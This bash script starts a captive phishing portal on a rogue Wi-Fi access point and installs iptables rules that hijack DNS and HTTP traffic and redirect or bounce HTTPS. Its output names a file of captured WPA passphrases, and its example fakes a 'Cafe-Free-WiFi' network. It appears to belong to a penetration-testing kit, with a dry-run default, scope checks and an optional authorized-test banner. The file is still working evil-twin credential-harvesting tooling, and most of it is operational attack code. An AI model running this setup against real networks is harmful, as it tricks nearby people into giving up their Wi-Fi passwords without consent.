#!/usr/bin/env bash
# portal.sh — start the captive portal and install the hijack/redirect rules.
# Default: DRY-RUN. Nothing listens and no firewall rules are touched until --go.
set -euo pipefail

HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
# shellcheck source=lib/common.sh
source "$HERE/lib/common.sh"

USAGE='Usage: portal.sh --iface IFACE --gateway IP --ssid SSID [options]

  --iface IFACE        AP interface (same as fakeap.sh)
  --gateway IP         rogue gateway / portal bind address, default 10.0.0.1
  --ssid SSID          SSID shown on the login page
  --port N             portal HTTP port, default 80
  --https-mode MODE    reject (default) | redirect | ignore
  --no-isolate         do not add the FORWARD isolation rule
  --banner             show an AUTHORIZED TEST notice on the login page
  --run-dir DIR        reuse a run directory (recommended: the fakeap run dir)
  --capture-dir DIR    override capture directory
  --go                 execute (default: dry-run)
  -h, --help           this text

Example:
  sudo bin/portal.sh --iface wlan0 --gateway 10.0.0.1 \
       --ssid "Cafe-Free-WiFi" --run-dir runs/20261203-120000-fakeap --go'

IFACE=""; GW="10.0.0.1"; SSID=""; PORT=80
HTTPS_MODE="reject"; ISOLATE=1; BANNER=0; RUN_DIR_ARG=""; CAPTURE_DIR=""

while (( $# )); do
  case "$1" in
    --iface)       IFACE="${2:?}"; shift 2 ;;
    --gateway)     GW="${2:?}"; shift 2 ;;
    --ssid)        SSID="${2:?}"; shift 2 ;;
    --port)        PORT="${2:?}"; shift 2 ;;
    --https-mode)  HTTPS_MODE="${2:?}"; shift 2 ;;
    --no-isolate)  ISOLATE=0; shift ;;
    --banner)      BANNER=1; shift ;;
    --run-dir)     RUN_DIR_ARG="${2:?}"; shift 2 ;;
    --capture-dir) CAPTURE_DIR="${2:?}"; shift 2 ;;
    --go)          set_go; shift ;;
    --dry-run)     set_dry; shift ;;
    -h|--help)     printf '%s\n' "$USAGE"; exit 0 ;;
    *)             usage_die 2 "unknown argument: $1"$'\n\n'"$USAGE" ;;
  esac
done

[[ -n "$IFACE" ]] || usage_die 2 "missing --iface"$'\n\n'"$USAGE"
validate_iface "$IFACE"
[[ -n "$SSID" ]] || usage_die 2 "missing --ssid"$'\n\n'"$USAGE"
validate_ssid "$SSID"
validate_gateway "$GW"
[[ "$PORT" =~ ^[0-9]+$ ]] || die "--port must be an integer"
(( PORT >= 1 && PORT <= 65535 )) || die "--port out of range"
case "$HTTPS_MODE" in reject|redirect|ignore) ;; *) die "--https-mode must be reject|redirect|ignore" ;; esac

mode_banner
require_root
scope_meta_load
assert_ssid_in_scope "$SSID"
check_cmd python3
check_cmd iptables

RUN_DIR="$(new_run_dir portal "$RUN_DIR_ARG")"
set_current_link "$RUN_DIR"
CAPTURE_DIR="${CAPTURE_DIR:-$RUN_DIR/captures}"
mkdir -p "$CAPTURE_DIR"
chmod 700 "$RUN_DIR" "$CAPTURE_DIR"
PORTAL_PID_FILE="$RUN_DIR/portal.pid"
PORTAL_LOG="$RUN_DIR/portal_server.log"
log "run dir: $RUN_DIR"
log "captures: $CAPTURE_DIR"

if [[ -f "$PORTAL_PID_FILE" ]] && validate_pid_alive "$(cat "$PORTAL_PID_FILE")"; then
  die "portal already running (pid $(cat "$PORTAL_PID_FILE")) — run teardown.sh first"
fi

if ! is_dry && ! ip link show dev "$IFACE" >/dev/null 2>&1; then
  die "interface $IFACE does not exist"
fi

if ! is_dry; then
  if ! ip -o addr show dev "$IFACE" 2>/dev/null | grep -qw "${GW}/24"; then
    die "$GW/24 is not configured on $IFACE — start fakeap.sh --go first"
  fi
fi

# dnsmasq from fakeap handles DNS; report if it is not up.
if [[ -f "$RUN_DIR/dnsmasq.pid" ]] && validate_pid_alive "$(cat "$RUN_DIR/dnsmasq.pid")"; then
  ok "dnsmasq is running (pid $(cat "$RUN_DIR/dnsmasq.pid"))"
else
  warn "no live dnsmasq pid in this run dir — DNS hijack depends on it (fakeap.sh starts it)."
fi

PORTAL_ARGS=(python3 "$HERE/portal_server.py"
  --bind "$GW" --port "$PORT" --ssid "$SSID"
  --portal-host "$GW" --capture-dir "$CAPTURE_DIR"
  --engagement "${ENGAGEMENT_ID:-}")
(( BANNER )) && PORTAL_ARGS+=(--banner)

printf '%sStart portal:%s\n' "$C_CYN" "$C_RST" >&2
printf '  %s$%s' "$C_DIM" "$C_RST" >&2
printf ' %q' "${PORTAL_ARGS[@]}" >&2
printf '\n' >&2

if ! is_dry; then
  nohup "${PORTAL_ARGS[@]}" >"$PORTAL_LOG" 2>&1 &
  echo $! > "$PORTAL_PID_FILE"
  chmod 600 "$PORTAL_PID_FILE"
  sleep 0.6
  if ! validate_pid_alive "$(cat "$PORTAL_PID_FILE")"; then
    err "portal failed to start — log:"
    sed -n '1,20p' "$PORTAL_LOG" >&2 || true
    exit 1
  fi
  if command -v curl >/dev/null 2>&1; then
    healthy=0
    for _ in $(seq 1 10); do
      if curl -fsS --max-time 1 "http://$GW:$PORT/healthz" >/dev/null 2>&1; then healthy=1; break; fi
      sleep 0.2
    done
    if (( healthy )); then ok "portal health check passed"; else warn "portal health check failed (see $PORTAL_LOG)"; fi
  fi
fi

# ---------- firewall ----------
printf '%sInstall hijack rules on %s:%s\n' "$C_CYN" "$IFACE" "$C_RST" >&2
iptables_add "$RUN_DIR" nat PREROUTING -i "$IFACE" -p udp --dport 53 \
  -m comment --comment "$TAG" -j REDIRECT --to-ports 53
iptables_add "$RUN_DIR" nat PREROUTING -i "$IFACE" -p tcp --dport 80 \
  -m comment --comment "$TAG" -j REDIRECT --to-ports "$PORT"

case "$HTTPS_MODE" in
  reject)
    # No TLS interception here: bounce 443 so clients fall back to HTTP/portal.
    iptables_add "$RUN_DIR" nat PREROUTING -i "$IFACE" -p tcp --dport 443 \
      -m comment --comment "$TAG" -j REDIRECT --to-ports 8443
    ;;
  redirect)
    warn "redirecting 443 to the HTTP portal will break TLS; clients may show errors."
    iptables_add "$RUN_DIR" nat PREROUTING -i "$IFACE" -p tcp --dport 443 \
      -m comment --comment "$TAG" -j REDIRECT --to-ports "$PORT"
    ;;
  ignore) : ;;
esac

if (( ISOLATE )); then
  iptables_add "$RUN_DIR" filter FORWARD -i "$IFACE" \
    -m comment --comment "$TAG" -j REJECT
fi

if ! is_dry; then
  if [[ "$(sysctl -n net.ipv4.ip_forward 2>/dev/null || echo 0)" == "1" ]]; then
    warn "net.ipv4.ip_forward=1; isolation REJECT rule still applies to $IFACE."
  fi
fi

cat >&2 <<EOF

Portal:  http://$GW:$PORT/login
Captures: $CAPTURE_DIR/wpa_psk_captures.jsonl
Stop:    sudo bin/teardown.sh --go --run-dir $(printf '%q' "$RUN_DIR")
EOF
